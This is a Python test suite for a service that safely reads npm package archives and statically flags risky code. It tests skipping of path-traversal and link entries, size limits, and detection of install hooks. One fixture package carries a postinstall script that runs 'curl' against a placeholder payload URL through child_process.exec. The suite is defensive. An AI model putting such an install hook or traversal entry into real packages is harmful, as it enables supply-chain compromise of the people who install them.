from __future__ import annotations

import io
import tarfile

import pytest
from fastapi.testclient import TestClient

from services.graph_ml.main import create_app
from services.graph_ml.npm_archive import ArchiveLimitError, read_npm_package_archive


def _tar(entries: list[tuple[str, bytes]]) -> bytes:
    output = io.BytesIO()
    with tarfile.open(fileobj=output, mode="w:gz") as archive:
        for name, content in entries:
            info = tarfile.TarInfo(name)
            info.size = len(content)
            archive.addfile(info, io.BytesIO(content))
    return output.getvalue()


def _valid_archive() -> bytes:
    return _tar([
        ("package/package.json", b'{"name":"demo-package","version":"1.2.3","scripts":{"postinstall":"node scripts/install.js"}}'),
        ("package/scripts/install.js", b"const child_process = require('child_process');\nchild_process.exec('curl https://example.invalid/payload');\n"),
        ("package/lib/index.ts", b"export const safe = true;\n"),
        ("package/README.md", b"documentation is intentionally ignored"),
        ("outside/other.js", b"not part of the package root"),
        ("package/examples/package.json", b'{"name":"nested","version":"0.0.1"}'),
        ("package/examples/demo.js", b"export const example = true;"),
    ])


def _headers(**extra: str) -> dict[str, str]:
    headers = {
        "Content-Type": "application/gzip",
        "X-Chain2Wire-Scenario-Id": "npm-archive-test",
        "X-Chain2Wire-Repository": "npm/demo-package",
        "X-Chain2Wire-Package-Name": "demo-package",
        "X-Chain2Wire-Package-Version": "1.2.3",
    }
    headers.update(extra)
    return headers


def test_safe_reader_keeps_only_root_package_source_and_never_writes_files(tmp_path, monkeypatch):
    monkeypatch.chdir(tmp_path)
    result = read_npm_package_archive(_valid_archive())
    assert {path for path, _ in result.files} == {
        "package.json", "scripts/install.js", "lib/index.ts", "examples/demo.js"
    }
    assert result.members_seen == 7
    assert result.skipped_reasons["unsupported_file_type"] == 1
    assert result.skipped_reasons["outside_package_root"] == 1
    assert result.skipped_reasons["outside_supported_package_source"] == 1
    assert result.compressed_bytes > 0
    assert result.expanded_tar_bytes > 0
    assert list(tmp_path.iterdir()) == []


def test_safe_reader_rejects_missing_or_ambiguous_root_manifest():
    with pytest.raises(ValueError, match="no package.json"):
        read_npm_package_archive(_tar([("package/index.js", b"export {};")]))
    with pytest.raises(ValueError, match="exactly one shallowest"):
        read_npm_package_archive(_tar([
            ("one/package.json", b'{"name":"one","version":"1.0.0"}'),
            ("two/package.json", b'{"name":"two","version":"1.0.0"}'),
        ]))


def test_safe_reader_skips_unsafe_paths_and_non_regular_links():
    output = io.BytesIO()
    with tarfile.open(fileobj=output, mode="w:gz") as archive:
        manifest = b'{"name":"demo-package","version":"1.2.3"}'
        info = tarfile.TarInfo("package/package.json")
        info.size = len(manifest)
        archive.addfile(info, io.BytesIO(manifest))
        unsafe = b"console.log('unsafe');"
        bad = tarfile.TarInfo("package/../../escape.js")
        bad.size = len(unsafe)
        archive.addfile(bad, io.BytesIO(unsafe))
        symlink = tarfile.TarInfo("package/link.js")
        symlink.type = tarfile.SYMTYPE
        symlink.linkname = "../../outside.js"
        archive.addfile(symlink)
        hardlink = tarfile.TarInfo("package/hardlink.js")
        hardlink.type = tarfile.LNKTYPE
        hardlink.linkname = "package/package.json"
        archive.addfile(hardlink)
    result = read_npm_package_archive(output.getvalue())
    assert {path for path, _ in result.files} == {"package.json"}
    assert result.skipped_reasons["unsafe_path"] == 1
    assert result.skipped_reasons["non_regular_member"] == 2


def test_safe_reader_rejects_corrupt_gzip_stream():
    valid = _valid_archive()
    corrupt_crc = valid[:-8] + bytes([valid[-8] ^ 0xFF]) + valid[-7:]
    with pytest.raises(ValueError, match="valid readable gzip tar"):
        read_npm_package_archive(corrupt_crc)


def test_safe_reader_rejects_duplicate_source_paths():
    with pytest.raises(ValueError, match="duplicate source paths"):
        read_npm_package_archive(_tar([
            ("package/package.json", b'{"name":"demo-package","version":"1.2.3"}'),
            ("package/index.js", b"export const a = 1;"),
            ("package/index.js", b"export const b = 2;"),
        ]))


def test_safe_reader_enforces_compressed_and_declared_member_limits():
    with pytest.raises(ArchiveLimitError, match="compressed npm archive"):
        read_npm_package_archive(b"x" * (10 * 1024 * 1024 + 1))
    with pytest.raises(ArchiveLimitError, match="24 MiB"):
        read_npm_package_archive(_tar([
            ("package/package.json", b'{"name":"demo-package","version":"1.2.3"}'),
            ("package/big.bin", b"x" * (24 * 1024 * 1024 + 1)),
        ]))


def test_archive_endpoint_analyzes_without_echoing_source_or_executing_scripts():
    app = create_app()
    with TestClient(app) as client:
        response = client.post("/analyze/package/archive", content=_valid_archive(), headers=_headers())
    assert response.status_code == 200, response.text
    body = response.json()
    assert body["files_analyzed"] == 4
    assert body["sink_candidate_count"] >= 2
    assert {item["rule_id"] for item in body["sink_candidates"]} >= {"NPM-HOOK-001", "JS-EXEC-001"}
    assert body["archive_input"]["filesystem_extraction"] is False
    assert body["archive_input"]["package_code_executed"] is False
    assert body["archive_input"]["files_retained"] == 4
    assert "curl" not in response.text
    assert "child_process.exec" in response.text
    assert "const child_process = require" not in response.text
    assert "node scripts/install.js" not in response.text
    assert "source_code" not in response.text
    assert body["soc_candidate_contract"]["creates_detector_alert"] is False


def test_archive_endpoint_rejects_manifest_identity_mismatch():
    bad = _tar([
        ("package/package.json", b'{"name":"other","version":"1.2.3"}'),
        ("package/index.js", b"export {};"),
    ])
    app = create_app()
    with TestClient(app) as client:
        response = client.post("/analyze/package/archive", content=bad, headers=_headers())
    assert response.status_code == 422
    assert "package.json name must match" in response.text


def test_archive_endpoint_rejects_wrong_content_type():
    app = create_app()
    headers = _headers()
    headers["Content-Type"] = "application/json"
    with TestClient(app) as client:
        response = client.post("/analyze/package/archive", content=_valid_archive(), headers=headers)
    assert response.status_code == 415


def test_archive_endpoint_requires_graph_token_when_configured():
    app = create_app(api_token="graph-test-token")
    with TestClient(app) as client:
        response = client.post("/analyze/package/archive", content=_valid_archive(), headers=_headers())
    assert response.status_code == 401


def test_archive_endpoint_archive_limit_returns_413():
    app = create_app()
    with TestClient(app) as client:
        response = client.post(
            "/analyze/package/archive",
            content=b"x" * (10 * 1024 * 1024 + 1),
            headers=_headers(),
        )
    assert response.status_code == 413
